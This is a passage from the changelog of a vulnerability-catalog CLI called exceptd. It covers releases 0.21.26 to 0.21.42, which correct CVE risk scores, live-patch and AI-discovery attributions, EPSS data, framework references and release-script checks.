`exceptd refresh --source epss` now rewrites an entry's EPSS score, percentile and date once its stored row is more than 30 days older than FIRST's current one, even when neither number has moved by more than 0.05. Before, a stable entry kept its old `epss_date` until the catalog gap audit reported it as more than 90 days stale. The catalog's EPSS data is refreshed to FIRST's 2026-10-27 publication, and every entry that carries an EPSS score has a row no more than 30 days old.

## 0.21.42 — 2026-10-05

CVE-2026-43284 and CVE-2026-43500 (Dirty Frag) and CVE-2026-46300 (Fragnesia) no longer record AI-assisted discovery, and each RWEP score is 15 points lower: CVE-2026-43284 moves from 53 to 38, CVE-2026-43500 from 47 to 32, and CVE-2026-46300 from 50 to 35. All three move from the Elevated band to the Standard band. No primary source credits an AI tool with finding them. The Dirty Frag entries quoted Sysdig as saying the flaws were "discovered ... using AI", a sentence Sysdig's write-up does not contain; Sysdig says only that AI assistance was likely, given the age of the defects. Hyunwoo Kim, an independent researcher, reported both flaws. The Fragnesia credit came from a Help Net Security report that cites no source. V12's disclosure credits William Bowling with the V12 team, and AlmaLinux credits Bowling.

The lessons, the exploit-availability matrix, the AI-discovered CVE triage playbook and the skills that cite these entries now give the same discovery credit and scores. The playbook uses Fragnesia as its example of an AI-discovery claim without independent corroboration. The `ai-attack-surface` and `zeroday-gap-learn` skills no longer state that 40% of the catalog's 2026 entries are AI-discovered; the catalog records 7 of its 196 CVE-2026 entries, and 17 of its 1,764 entries overall, as AI-discovered.

The Fragnesia entry no longer cites five pages that return HTTP 404 (at The Register, BleepingComputer, SecurityWeek, an earlier Help Net Security address and the Rocky Linux forum). It cites the live Microsoft and Help Net Security pages, V12's disclosure on oss-security and V12's blog instead, and its vendor advisories no longer list the Rocky Linux forum thread. The Dirty Frag entries cite Kim's oss-security disclosure and the Sysdig write-up.

The three entries now record their finders as `human_researcher`. The catalog schema describes that value as an outside finder whom no primary source credits with AI tooling, and `ai_discovery_notes` records any unverified claim of AI assistance; it does not state that no AI tool was used. The AI-discovered CVE triage playbook is at version 1.0.1, with a dated changelog record for the Fragnesia correction; it no longer lists Fragnesia among the CVEs it scans for or carries a Fragnesia recheck directive, so a run no longer reports Fragnesia as an AI-discovered match.

## 0.21.41 — 2026-10-05

28 more catalog entries recorded a live patch and took 10 points off their RWEP score, and none of them has a runtime patch that reaches every affected install, so each now records no live patch and its RWEP rises by 10. After this release no catalog entry takes the live-patch credit. The catalog schema reserves `live_patch_tools` for mechanisms that patch a running system without a restart, such as kpatch, Ksplice or kGraft, and lists updates that need a service restart or reboot under `vendor_update_paths`. The schema now describes `live_patch_available`: it is true only when a live patch that needs no restart reaches every affected population, and when live patches reach only some products, releases or kernels it is false, `live_patch_tools` is empty and `live_patch_notes` names what they reach and at least one population they do not. `vendor_update_paths` now also carries such a partial live patch, with the population it covers. `exceptd refresh --curate` asks the live-patch question with the same criterion and accepts `live_patch_available: true` only when the answers also carry `live_patch_all_populations: true`, the curator's confirmation that the live patch reaches every affected population; a draft whose `live_patch_available` is true with no tool named, or false with a tool listed, is no longer promoted. The catalog tests fail when an entry records a live patch without being listed as reviewed.

For 19 of the entries the recorded "live patch" was something else. On 6 it was the version upgrade the fix ships in (GitHub Copilot and Visual Studio for CVE-2025-53773, Windsurf, mcp-server-kubernetes, LiteLLM, marimo and Ivanti EPMM). On 5 it was removing or blocking malicious package versions (TrapDoor, oob.moika.tech, Mini Shai-Hulud CVE-2026-45321, elementary-data and node-ipc). On 4 it was a mitigation (CRI-O CVE-2024-3154, the Anthropic MCP SDK CVE-2026-30623, NGINX CVE-2026-42945 and PAN-OS CVE-2026-0300). On 4 it was a Microsoft Defender update through Defender's own update channel (BlueHammer CVE-2026-33825, UnDefend, CVE-2026-41091 and CVE-2026-45498), which needs no Windows reboot and already adds no reboot factor. Those steps now sit under each entry's `vendor_update_paths`, and the live-patch notes say why the entry takes no live-patch credit.

The other 9 entries do have a runtime patch, but it covers only part of the affected population. The 0patch micropatches for CVE-2020-0683, CVE-2018-8174, CVE-2018-8440, CVE-2022-21919, CVE-2021-34484, CVE-2022-44698 and CVE-2022-41049 cover only the Windows builds they target and need the 0patch agent; 0patch's micropatch for CVE-2022-41049 lists Windows 10 up to 21H2, Windows 11 21H2 and Windows Server 2019 and 2022, but not Windows 11 22H2, which Microsoft's update fixes. The Sophos hotfixes for CVE-2022-1040 and CVE-2022-3236 install without a reboot only on the firewall versions they were published for, and Sophos's advisories require users of older versions to upgrade. Because Sophos Firewall restarts when its firmware version changes, CVE-2022-1040 now records that its fix needs a reboot, as CVE-2022-3236 already did, which adds 5 points: its RWEP moves from 64 to 79 in this release, from the High band to Urgent. CVE-2022-41049, CVE-2022-44698 and CVE-2022-3236 had no `vendor_update_paths`; each now lists the vendor update for every affected release and the runtime patch with the population it covers, and for CVE-2022-41049 that includes the 0patch micropatch as the only fix for Windows 7 and Windows Server 2008 R2. The `vendor_update_paths` of CVE-2018-8440, CVE-2022-21919 and CVE-2021-34484 now also list the 0patch micropatch and the Windows builds it covers.

The RWEP notes on 18 of the entries now list the factors that make up the score, and the lesson and framework-gap texts that called a configuration change a live-patch path now call it a mitigation. 17 skills that gave the Copilot, Windsurf, MCP SDK and Mini Shai-Hulud entries their old scores, or listed their upgrade as a live patch, now match the catalog: CVE-2025-53773 scores 40, CVE-2026-30615 45, CVE-2026-30623 40 and CVE-2026-45321 80.

## 0.21.40 — 2026-10-05

On Windows, the CLI's atomic writes and file moves now retry a rename that fails with EPERM, EACCES or EBUSY while another process holds the file open, as `npm run build-indexes` already did. The retry covers the catalog writes of `exceptd refresh --apply` and `refresh --advisory --apply`, CVE curation, the prefetch cache, the citation cache, attestation files, the `refresh --network` swap of the installed catalog and `scripts/refresh-upstream-catalogs.js`. A rename that still fails after ten attempts, about one second in all, reports its error as before, and any other rename error is reported at once.

## 0.21.39 — 2026-10-05

Twelve Linux kernel entries recorded a live patch and took 10 points off their RWEP score, although the live patches for those flaws reach only some of the affected kernels. Each entry now records no live patch. Its live-patch notes name the kernels that have one and at least one affected population that does not, such as Android, RHEL 5, Ubuntu releases outside Canonical Livepatch, SUSE Liberty Linux 9 or kernels built from source, and the distribution trackers and advisories behind the notes are added to the entry's sources. RWEP rises by 10 on each: CVE-2026-31431 (Copy Fail) from 90 to 100, CVE-2026-53362 from 87 to 97, which moves it into the Immediate band, CVE-2016-5195 (Dirty COW) from 74 to 84, CVE-2022-0492 and CVE-2025-38352 from 73 to 83, CVE-2024-1086 and CVE-2021-3493 from 69 to 79, CVE-2025-39682, CVE-2017-1000253 and CVE-2022-0847 (Dirty Pipe) from 67 to 77, and CVE-2022-0185 from 65 to 75, each of which moves from the High band to Urgent. CVE-2026-46300 (Fragnesia) also now records that its kernel update needs a reboot, which adds 5 points, so it moves from 35 to 50 and from the Standard band to Elevated.

Several entries credited a live-patch tool that shipped no patch for that CVE. The notes no longer credit Red Hat kpatch or Canonical Livepatch for CVE-2022-0847, kpatch, Oracle Ksplice or SUSE kGraft for CVE-2017-1000253, or Ksplice for CVE-2022-0185, CVE-2024-1086 and CVE-2022-0492. The CVE-2026-46300 entry listed AlmaLinux and CloudLinux kernel updates, which need a reboot, as live patches. The CVE-2026-53362 entry said Red Hat had no kpatch; it now records the kpatch for the RHEL 10.2 kernel build 6.12.0-211.16.1.el10_2 in RHSA-2026:43826. The RWEP notes on CVE-2026-31431, CVE-2026-46300, CVE-2022-0492 and CVE-2025-38352 now list the factors that make up the score.

The lesson and catalog texts that described those live patches, 29 in all, now match the notes, and 16 skills, `AGENTS.md` and `CONTEXT.md` give Copy Fail RWEP 100 and Fragnesia RWEP 50 with no live-patch credit. The AI-discovered CVE triage playbook gives Fragnesia's RWEP as 50, 75 on a KEV listing and 95 on confirmed exploitation. A remediation path can now set `requires_preconditions: true`, and validate then selects it only when all of its preconditions are satisfied, never as a fallback; when every path requires preconditions that are not satisfied, validate proposes none, and the CSAF remediation and OpenVEX action statement say that no remediation path is eligible in place of pointing at a selected path or at a catalog live patch. The kernel playbook's live-patch path sets it, so when a kernel CVE matches and the operator has not confirmed a live patch for the host's kernel, the playbook proposes the scheduled kernel upgrade; a confirmed live patch still comes first. The live-patch path now says to confirm the patch is loaded and that the host still needs the fixed kernel package at its next reboot, where it said no reboot was required. The briefing no longer says operators who adopted live patching are not affected by Copy Fail: it names the kernels live patches reach and the ones they do not, and says a covered host is protected only once the CVE-specific live patch is loaded, as `kpatch list` or `canonical-livepatch status` shows. The `AGENTS.md` Copy Fail example and the `policy-exception-gen`, `security-maturity-tiers`, `container-runtime-security`, `threat-model-currency`, `kernel-lpe-triage` and `defensive-countermeasure-mapping` skills now give the fixed kernel and a reboot as the path for a host without a live patch, with untrusted users and workloads kept off the host (drained, for a container node) until it reboots, and the `exploit-scoring` Immediate band says the same for a local privilege escalation, and say network isolation alone does not stop a local privilege escalation, where they offered network isolation as the alternative to a live patch. The kernel and hardening playbooks give Copy Fail's KEV date as 2026-05-01 in place of 2026-03-15, and the Copy Fail entry's affected text and the `kernel-lpe-triage` skill add RHEL 10, OpenShift RHCOS, Ubuntu 25.10 and Debian 13. Its affected versions now give NVD's range for each stable branch from 4.14, ending at the fixed releases 5.10.254, 5.15.204, 6.1.170, 6.6.137, 6.12.85, 6.18.22 and 6.19.12, and the 7.0-rc1 to 7.0-rc6 release candidates, in place of an upper bound of 6.8.10 that left out newer affected kernels. CVE-2026-46300 (Fragnesia), CVE-2025-38352 and CVE-2017-1000253 likewise now give a range per stable branch from the kernel.org CVE record or NVD, in place of single bounds (`< 6.8.11`, `< 5.10.236`, `< 3.10.77`) that left out affected branches; Fragnesia's ranges start at 3.9, where the coalescing code it abuses was added, and the `exploit-scoring` and `kernel-lpe-triage` skills say so in place of 5.10. The Fragnesia entry, its lesson, the exploit-availability matrix and six skills no longer say the Dirty Frag patch introduced Fragnesia: they say the defect dates from Linux 3.9 and became exploitable after the Dirty Frag fix for CVE-2026-43284 (commit f4c50a4034e6, 2026-05-05), as Hyunwoo Kim's analysis on oss-security reports. The `policy-exception-gen` no-reboot exception and the `compliance-theater` KEV SLA no longer offer network isolation as the alternative to a live patch for a kernel local privilege escalation; they require keeping untrusted users and workloads off the host until it reboots into the fixed kernel. CVE-2025-38352's Android scope now ends at the 2025-09-05 security patch level, the section of the September 2025 Android bulletin that lists the fix, in place of 2025-09-01.

The skill catalog-facts gate (`scripts/check-skill-catalog-facts.js`) now compares a Live Patch cell that begins with No and goes on to say no, not, none or never, such as "No (live patches cover some distributions' kernels only; no live-patch credit)", with the catalog. It read the second negation as a qualifier and left the cell uncompared. A No followed by another qualifier ("No (kpatch pending)"), by wording that says the answer is not known or not checked ("No (none known)", "No (not verified)") or by a later Yes is still not compared.

When a matched CVE takes no live-patch credit, the playbook run's `matched_cves` now carries the entry's `live_patch_notes`, and the CSAF `vendor_fix` remediation and the OpenVEX action statement end with "Live-patch notes:" followed by the notes, so an operator on a kernel that has a live patch can find it.
## 0.21.38 — 2026-10-05

Three ATT&CK technique names in the catalog now match ATT&CK 19.2: T1195.001 is "Supply Chain Compromise: Compromise Software Dependencies and Development Tools", T1195.002 is "Supply Chain Compromise: Compromise Software Supply Chain", and T1059.013 is "Command and Scripting Interpreter: Container CLI/API". T1059.013 was labeled "Cloud API", which is the name of T1059.009. T1574.012 (COR_PROFILER) now lists the Stealth and Execution tactics ATT&CK 19.2 assigns to it, in place of Persistence, Privilege Escalation and Defense Evasion, and its description no longer names the GreenPlasma entry, which maps to T1574 and T1068. The `mlops-security` and `self-update-integrity` skills use the corrected names.

A new predeploy gate, `scripts/check-attack-catalog-currency.js`, compares the ATT&CK catalog with the Enterprise, ICS and Mobile STIX bundles of the release in `_meta.attack_version`, downloaded from that release's tag of `mitre-attack/attack-stix-data` and cached under `.cache/upstream/attack/`. It fails when a catalog id is absent, revoked or deprecated upstream, when a name or `stix_id` differs from upstream, or when an entry lists a tactic upstream does not assign. A sub-technique name may be written as MITRE stores it or as "Parent: Child", and a trailing qualifier such as "(ICS)" is accepted. The gate exits 2 when it cannot reach the release and has no cached copy.

`node scripts/check-test-count.js --update-baseline` no longer lowers the baseline when the suite has fewer tests than it records. It raises the baseline to a higher count and keeps it otherwise, so a release that loses one test, which the one-test tolerance allows, does not reset the floor to the lower count. To lower the baseline on purpose, add `--allow-decrease`.

## 0.21.37 — 2026-10-05

Five catalog entries recorded that no fix was available, although the vendor has released one. Each now records the fix, which takes 15 points off its RWEP score: Dify 1.3.0 and 0.15.6 fix CVE-2024-12776 (RWEP 44 to 29), Dify 1.4.2 fixes CVE-2025-1796 (44 to 29), Dify 1.13.0 fixes CVE-2025-56520 (30 to 15), ClearML SDK 1.14.2 fixes CVE-2024-24591 (38 to 23), and H2O-3 3.46.0.1 fixes CVE-2023-6016 (48 to 33). The affected versions, update paths and live-patch notes of those entries name the fixed release, and the lesson and framework-gap texts that said no fix exists now name it.

Two entries still record no fix, because no release closes the issue in its default configuration, and each now says why. For CVE-2023-6038, H2O-3 3.46.0.1 adds the `-file_deny_glob` deny list, but its default pattern leaves most paths readable. For CVE-2024-24590, ClearML SDK 1.14.3 adds a hash check that does not stop a malicious pickle uploaded with its own hash, and SDK 2.1.7 adds an option, off by default, that blocks pickled artifacts. The CVE-2024-24590 update path now leads with upgrading to 2.1.7 and turning that option on with `CLEARML_BLOCK_PICKLED_ARTIFACTS=1`, `sdk.storage.block_pickled_artifacts: true` or `get(block_unsafe_artifacts=True)`, and its affected versions now read ">= 0.17.0".

Five entries that record no fix no longer add 5 points for a reboot, since there is no update to restart into: the DASAN GPON router flaws CVE-2018-10561 (RWEP 92 to 87) and CVE-2018-10562 (93 to 88), whose RWEP notes say that carrier-specific firmware, where a carrier supplies it, needs a device reboot, and the end-of-life Cisco IOS 871 router flaw CVE-2008-4128 and Zyxel DSL CPE flaws CVE-2024-40890 and CVE-2024-40891 (70 to 65). No catalog entry without a fix now adds the reboot factor, and a test holds that.

Five entries whose live-patch notes said that no fix had been published "as of this writing" now give the date of the check, 2026-10-04, and the newest release checked: CVE-2026-45829 in ChromaDB, CVE-2024-5565 in Vanna.AI, CVE-2024-12366 in PandasAI, and CVE-2026-31229 and CVE-2026-31230 in the Adversarial Robustness Toolbox.

The UnDefend entry (BUG-2026-NIGHTMARE-ECLIPSE-UNDEFEND) now names Microsoft Defender Antimalware Platform 4.18.26040.7 as the first fixed version and KB4052623 as the update channel, and cites Huntress's own report of the in-the-wild exploitation, which the entry had attributed to ProArch. A new `aliases_note` records that the disclosing researcher stated on 2026-05-23 that UnDefend is CVE-2026-45498; Microsoft's advisory does not name UnDefend, so CVE-2026-45498 keeps its own entry. The affected versions on CVE-2026-45498 now read ">= 4.0.0.0, < 4.18.26040.7", the range in Microsoft's CVE record, in place of a range that began at 4.18.26030.3011, which MSRC lists as the last affected version.

The affected-version lists of the entries above hold only version ranges, such as "Dify < 1.13.0" and "H2O-3 >= 3.36.0.1, <= 3.44.0.3", so the CSAF product tree in the evidence package lists each affected product with its range. A product whose name has more than one word, or a qualifier such as "(pip)", uses the `vendor/product@range` form, such as "Microsoft/Defender-Antimalware-Platform@>= 4.0.0.0, < 4.18.26040.7", "ClearML/clearml@>= 0.17.0" and "PandasAI/pandasai@<= 2.4.2", so that the CSAF product tree records the whole range under the product's name. CVE-2024-12366 (PandasAI) and CVE-2026-45829 (ChromaDB) had recorded a single version under a product named after the qualifier. The explanation of each range is in the entry's affected text.

The CSAF product tree now writes an affected version made only of comparison clauses, such as ">= 3.36.0.1, <= 3.44.0.3" or ">= 5.3 < 6.18.29", as a `product_version_range` branch in the vls form CSAF 2.0 defines, such as ">=3.36.0.1|<=3.44.0.3", in place of a `product_version` branch, which CSAF 2.0 limits to a single version. An affected version given as "== 2.23.3" becomes the `product_version` "2.23.3".

## 0.21.36 — 2026-10-05

`node scripts/release.js watch` and `merge` now stop when the codex review bot has posted a finding as a top-level pull request comment. The bot posts a finding it cannot attach to a line of the diff as a PR comment with a P0 to P3 badge instead of a review thread, and the thread check did not read those comments, so `watch` reported the PR as clean while a P1 was open. A finding comment now blocks until the bot posts a later "Didn't find any major issues" comment or reacts to the PR with 👍. `watch` lists each blocking comment with its badge, title and link. When the bot cannot re-review, set `RELEASE_ACK_BOT_COMMENTS` to the comma-separated ids of the comments you have fixed. A failed or unreadable comment or reaction lookup stops the phase.

## 0.21.35 — 2026-10-04

The 239 catalog entries promoted from CISA KEV import drafts kept the draft's placeholder values for discovery, exploit complexity, reboot and live patch. Each now carries values taken from the vendor advisory, the CVE record and the finder's own write-up, and the notes on each field name the source. 176 entries credit an outside researcher and 38 the vendor's own research team; the other 22 keep `unknown`, and their note says that no source names who first found or reported the flaw. Three were found with AI tooling, and they now record AI discovery, which adds 15 points to their RWEP score: CVE-2025-58360 in GeoServer (found with XBOW), CVE-2026-34197 in Apache ActiveMQ (found at Horizon3.ai with an AI model) and CVE-2026-1731 in BeyondTrust Remote Support (Hacktron AI). Exploit complexity, which the draft set to moderate on every entry, is now low on 220 and high on 19.

42 entries whose fix restarts a service or an application, with no host reboot, no longer add 5 points for a reboot. 18 entries name a reload-free fix in their live-patch notes and still record no live patch, because the fix reaches only part of the affected devices: a Windows hotpatch, which installs only on hotpatch-enrolled devices on eligible releases, on 15; Canonical Livepatch and kpatch, which cover some distributions' kernels, on CVE-2021-22555 and CVE-2023-0386; and Dell's remediation script on CVE-2026-22769, which runs only on RecoverPoint for VMs 5.3 SP4 P1 through 6.0 SP3 P1. The D-Link DIR-823X (CVE-2025-29635), DNR-322L (CVE-2022-40799) and DIR-859 (CVE-2024-0769) are end-of-life and D-Link has released no fix, so those entries now record that no fix is available, which adds 15 points, and no longer add 5 points for a reboot. RWEP moves on 47 entries. 41 fall: 30 from 77 to 72, which leaves the Urgent band, 7 from 83 to 78 and 4 from 57 to 52. 6 rise, and 2 of them enter the Immediate band: CVE-2026-1731 to 98 and CVE-2026-34197 to 92. CVE-2025-58360, CVE-2025-29635, CVE-2022-40799 and CVE-2024-0769 rise to 87. The RWEP note on each of the 239 entries lists the factors that make up the score, and each entry's `last_updated` and `source_verified` are now 2026-10-04.

The lesson for each entry now names the same discovery source as the catalog, the three AI-discovered entries name the tool in their attribution note, and the catalog's declared AI-discovery rate moves from 0.010 to 0.011 (20 of 1,764 entries). 167 lesson and framework-gap texts that described the draft's placeholders now state the curated values, and the texts that quoted an old RWEP score now quote the new one. The catalog-gap audit counts no `import-stub` text, and its budget is now 0, so the gate fails on any text that brings the placeholder back.

## 0.21.34 — 2026-10-04

Four catalog entries recorded the patch state from the week they were added, and now record the fixes released since then. Microsoft fixed the BitLocker recovery-environment bypass cataloged as `BUG-2026-NIGHTMARE-ECLIPSE-YELLOWKEY` as CVE-2026-45585, and the CTFMON privilege escalation cataloged as `BUG-2026-NIGHTMARE-ECLIPSE-GREENPLASMA` as CVE-2026-45586, both in the June 2026 Windows security updates. On 2026-06-09 it re-released CVE-2020-17103 with the June 2026 cumulative updates as the fix for the MiniPlasma regression (`CVE-2020-17103-REREGRESSION-2026`). These three entries now record a fix and list the update for each Windows release, and their RWEP scores are 15 points lower: YellowKey moves from 45 to 30, GreenPlasma from 50 to 35 and MiniPlasma from 55 to 40. Each now lists Microsoft's Security Update Guide record as its vendor advisory, where it listed news articles, and lists as affected the products that record marks affected. GreenPlasma adds Windows 10 1607 through 22H2 and Windows Server 2012 through 2019. MiniPlasma no longer lists Windows 10 22H2 or Windows Server 2022, and YellowKey no longer lists Windows Server 2022, because Microsoft's records do not list them. Their update paths name the June 2026 update for each Windows release, where they said to watch MSRC for a future fix. YellowKey and GreenPlasma keep the identifiers they were cataloged under and list their Microsoft CVE as an alias, so `exceptd cve CVE-2026-45585` and `exceptd cve CVE-2026-45586` return those entries. Their EPSS notes point to that CVE, and their CVSS notes cite Microsoft's scores: YellowKey now carries 6.8 for CVE-2026-45585, where it carried an estimated 6.4, and GreenPlasma's 7.8 matches Microsoft's score for CVE-2026-45586. CVE-2026-46333 now names the live patches for RHEL-family and Debian kernels: KernelCare published one to its main feed on 2026-05-18, and Red Hat issued kpatch-patch updates from 2026-06-04. Its RWEP score stays at 35 with no live-patch credit, because Ubuntu, Amazon Linux and SUSE kernels are also affected and have no documented live patch.

35 catalog and lesson texts described a state relative to when they were written ("as of catalog entry", "T+3 days", "not yet available", "not yet confirmed"). They now give the date of each observation and what the primary source showed on 2026-10-04. The framework-gap texts on the Windows entries that said no patch existed now give the dates between the public proof of concept and Microsoft's fix. The CVE-2026-58644 SharePoint entry states that CISA's KEV feed dated 2026-10-02 lists its ransomware use as Unknown, and the CVE-2026-31229 and CVE-2026-31230 CVSS notes state that NVD lists both records as Deferred.

94 exploitation notes and 5 public-exploit descriptions said "as of curation", "at the time of curation", "at intake" or "when this entry was written" without a date. They now give the date the entry's sources were checked. The 78 exploitation notes on CVEs that did not mention KEV now state that CISA's KEV catalog (feed dated 2026-10-02) does not list the CVE, and the 14 that cited a KEV check against the live catalog now give its date. The YellowKey and GreenPlasma notes state that Microsoft's records mark both flaws as not exploited. Every changed entry's `last_updated` is now 2026-10-04, so `validate-cves --since` includes it.

`exceptd refresh` (the KEV, EPSS and NVD sources), `exceptd prefetch`, `validate-cves` and KEV discovery now read the CVE ids that an entry lists in `aliases[]`, as well as the ids entries are keyed by. A change read through an alias is reported on the entry that lists it and held for review, so `refresh --apply` does not write it, because an alias can name only part of what the entry covers. `validate-cves` marks those rows with `*`, lists the entry behind each one, and reports drift on such a row as `drift-review` without failing the run. `validate-cves` reads `EXCEPTD_CVE_CATALOG` for the catalog path, as `refresh` does. KEV discovery no longer drafts a new entry for a KEV-listed CVE that an entry already lists as an alias. `refresh --advisory` and `refresh --curate-batch` refuse to add an entry for such a CVE and name the entry that lists it (`refresh --advisory` exits 4), and the KEV, GHSA and OSV sources skip it when they add drafts. `exceptd framework-gap <framework> <CVE>`, the cross-reference API (`byCve()`, `globalFrameworkContext()` and `theaterTestsFor()`), RWEP scoring and `refresh --curate` resolve a CVE id that an entry lists as an alias to that entry and its lesson. A VEX statement applies to a matched CVE when it names the id the playbook cites or the entry's key. One that names only another of the entry's aliases is reported on the matched CVE as `vex_alias_unapplied` and does not drop it or mark it fixed, because an alias can cover only part of an entry. An advisory feed item that names an aliased CVE no longer raises a new-CVE diff. The skill linter and the playbook validator accept a citation of an aliased CVE, and the skill catalog-fact gate compares such a citation with the entry's values.

## 0.21.33 — 2026-10-04

Framework references now name the current versions of the UK NCSC Cyber Assessment Framework (4.0, released 4 August 2025) and SLSA (1.2). The UK CAF entry lists B2 Identity and Access Control, where it named B3, and D1 Response and Recovery Planning. Its AI gap no longer says AI is not addressed: CAF 4.0 covers automated decision-making under B4, with guidance that machine-learning models be auditable, and the gap now names what it leaves out (prompt injection, agent tool trust and other LLM-specific attack surfaces). Every UK CAF registry entry now names CAF v4.0, as do the fuzz-testing, energy-sector and IdP-incident skills and a lesson that cited v3.2. The IdP-tenant registry entry, the IdP-incident playbook and its skill cited outcome B2.b, which is Device Management; they now cite B2.d, Identity and Access Management. The SLSA Source Track Level 3 registry entry now describes Level 3's continuous technical controls on top of Level 2's retained history and source provenance; it used to require every revision to be signed, which no SLSA level does. Two skills described SLSA v1.1 as a draft that adds levels above Build L3 or a machine-learning profile. v1.1 is retired and added neither, so their forward-watch items now track the SLSA working draft. A container-runtime skill row cited CAF B2.b "technical configuration"; it now cites B4.b Secure Configuration.

`manifest.json` now takes its `atlas_version_date` and `attack_version_date` from the pinned ATLAS and ATT&CK catalogs, so they follow every pin bump. They had fallen behind: ATLAS v2026.09 showed 2026-08-07 instead of its 2026-09-15 release, and ATT&CK v19.2 showed 2026-05-12 instead of 2026-08-05. exceptd.com reads these fields.

## 0.21.32 — 2026-10-04

`node scripts/release.js commit` and `push` now stop when the working tree holds changes that no release commit carries, and list them. A resumed `commit` on a branch whose HEAD already had the release commit used to report success without committing those changes, and `push` then sent the branch without them. A resumed `commit` now also finds the release commit under follow-up commits on the branch, so it verifies the existing release instead of attempting a second one, and it checks the signature of every commit the push would send, the release commit first. It reads the branch's commits above `main`, or above `origin/main` in a clone that has no local `main`, and stops with the fetch command to run when neither exists.

## 0.21.31 — 2026-10-04

The catalog-gap audit has a new class, `import-stub`: a curated catalog or lesson text that still carries the KEV import draft's placeholder ("Bulk-imported from CISA KEV", "at bulk-import time", "Treat as moderate-by-default", "in a future refresh"). `exceptd refresh --curate-batch` refuses a batch that submits one. The audit counts 1,370 such texts on the 239 entries promoted from import drafts, and its budget falls as those fields are curated: the budget test fails when the count is above the budget and also when it is below, so the release that curates them lowers the budget with them.

## 0.21.30 — 2026-10-04

239 catalog entries imported from CISA's Known Exploited Vulnerabilities catalog recorded a public exploit because they were KEV-listed, which added 20 points to their RWEP score. For the 61 that have an exploit in Exploit-DB or a Metasploit module that performs the attack (an `exploit/`, `auxiliary/admin/` or `auxiliary/gather/` module), the public-exploit description now names it. Metasploit scanner and post-exploitation modules and nuclei templates are checks, not exploits, and do not count: CVE-2011-3402, whose only listing is a Duqu forensic check, now records no public exploit. 67 have no exploit listed in Exploit-DB, Metasploit, nuclei-templates or the PoC-in-GitHub index, and 34 of those were checked against their NVD references, researcher and vendor advisories and a web search. 15 have a public reproduction, and their description now says what and, for an advisory or write-up, where. 19 have none. Those 19 and CVE-2011-3402 now record no public exploit, and their RWEP score is 20 points lower (19 move from 77 to 57, and CVE-2023-21529 moves from 83 to 63). The 61 lesson and framework-gap texts on those 20 entries that claimed a proof of concept no longer do, and the 36 that quoted the old RWEP score now quote the new one. The other 33, and the 48 entries listed only through a nuclei template or a Metasploit scanner module, keep their public-exploit flag until they are checked. The RWEP note on the 96 changed entries lists the factors that make up the score.

## 0.21.29 — 2026-10-04

244 catalog entries carried a CVSS score estimated when they were imported, mostly from the CVE's title in CISA's Known Exploited Vulnerabilities catalog, and 197 of them did not match NVD. Those 197 now carry NVD's score and vector: 181 had a different score, often 9.8 where NVD records 8.8 with user interaction required, or a network attack vector where NVD records a local one, and 16 had the right score with a different vector. The CVSS note on all 244 entries now names the NVD record and who scored it (NVD, CISA-ADP or the CNA), where it used to call the score an estimate. The 330 lesson and framework-gap texts that quoted an estimated score now state NVD's score and the matching severity. The CVE-2026-3055 Essential Eight and CVE-2024-42009 NIS2 gap statements argued from the estimated score; they now state the gap that remains at NVD's score: patching does not invalidate session material an attacker already read, and does not address mail the script already took.

On 82 of those entries the attack preconditions written from the estimated vector contradicted NVD's. 297 lesson, indicator and framework-gap texts now state the precondition NVD's vector records. Where they described an unauthenticated attacker, they now name an account holder or an administrator. Where they said no user interaction was needed, they now name the user's action. Network-reachable claims on local flaws, and low complexity on high-complexity flaws, are corrected too. The 41 indicators that watched for "Unauthenticated requests" now name the account the flaw requires, and they still flag an exploit-shaped request with no matching legitimate login, or with no session at all, as a sign of stolen credentials or an authentication bypass. Each lesson's privileges-required and complexity values now open with the level the vector records. Where CISA's or NVD's description states a different precondition, as for CVE-2026-20128, the text names what each source says. CVE-2025-20333, CVE-2025-49704 and CVE-2024-1708 are exploited through documented chains with an authentication bypass (CVE-2025-20362, CVE-2025-49706 and CVE-2024-1709), so their indicators, privileges and framework gaps cover both the authenticated flaw and the unauthenticated chained path. CVE-2025-43200 keeps its zero-click wording, because Citizen Lab documented zero-click delivery through iMessage that Apple confirmed for this CVE; its attack-vector description notes that CISA-ADP's vector records user interaction.

## 0.21.28 — 2026-10-04

`exceptd refresh --source epss` now fills EPSS for an entry that has none when FIRST publishes a complete row for it. It used to refresh only entries that already carried a score, so 405 catalog entries had no EPSS score, percentile or date. They now carry the 2026-10-03 publication, as do 131 entries whose score had moved by more than 0.05. Their EPSS notes state the score and its date, where they used to say EPSS would be pulled in a later refresh. FIRST publishes no score for CVE-2026-0766 as of 2026-10-03, and its note says so.

## 0.21.27 — 2026-10-04

The control-gap registry now spells each framework one way, so a full framework name passed to `exceptd framework-gap` reaches every control of that framework. `NIST SP 800-53 Rev 5` now reaches `NIST-800-53-IA-5-Federated` and `NIST-800-53-AC-2-Cross-Account`, and `UK NCSC Cyber Assessment Framework` reaches all eight UK CAF controls, where it reached five. The names `EU NIS2 Directive (Directive (EU) 2022/2555)`, `EU DORA (Regulation 2022/2554)`, `PCI DSS v4.0.1`, `NIST SP 800-218 (Secure Software Development Framework v1.1)`, `SLSA v1.0 (Supply-chain Levels for Software Artifacts)`, `SOC 2 (AICPA Trust Services Criteria)` and `OWASP Top 10:2021` likewise reach the controls that carried another spelling. The NCSC CAF lag score counts all eight open UK CAF controls, where it counted seven. Each control keeps its own version, and the DORA and SLSA sub-instrument names keep their suffixes. A name passed in one of the old spellings, such as `UK NCSC CAF` or `NIST 800-53 Rev.5`, no longer matches; the short ids `UK-CAF`, `NIS2`, `DORA` and `NIST-800-53` still match every control through its id.

## 0.21.26 — 2026-10-04

`exceptd framework-gap` now prints a coverage gap for every control a lesson marks inadequate. 320 controls in 62 lessons carried no gap text, so `coverage_gap` printed null for each of them. Each now carries one sentence on why the control falls short for that CVE, drawn from the entry's framework control statement. A test fails any inadequate control that has no gap text.

## 0.21.25 — 2026-10-04

